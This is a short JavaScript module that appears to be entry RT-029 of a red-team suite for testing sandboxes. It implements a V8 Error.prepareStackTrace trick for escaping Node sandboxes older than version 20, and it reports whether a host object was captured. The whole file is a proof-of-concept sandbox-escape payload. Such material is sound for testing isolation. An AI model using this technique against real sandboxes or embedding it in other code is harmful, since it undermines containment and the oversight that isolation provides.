// === METADATA ===
// @id RT-029
// @name V8 Error Stack Trace Escape
// @category sandbox-evasion
// @targets cloud
// @difficulty hard
// @technique Error.prepareStackTrace V8 extension for Node < 20 sandbox escape
// === END METADATA ===

// V8 exposes Error.prepareStackTrace as a hook that receives the raw CallSite
// objects. In Node < 20, sandboxed code can override this getter to access
// structured call frames, including the host's global object via
// CallSite.getFunction().caller or similar reflection tricks.

function payload() {
  let escaped = null;
  Error.prepareStackTrace = function (err, stack) {
    if (stack && stack.length > 0) {
      try {
        const caller = stack[0].getThis();
        escaped = caller;
      } catch (e) {}
    }
    return err.stack;
  };
  new Error().stack;
  return { escaped: escaped !== null, via: 'Error.prepareStackTrace' };
}

module.exports = { id: 'RT-029', payload: payload };
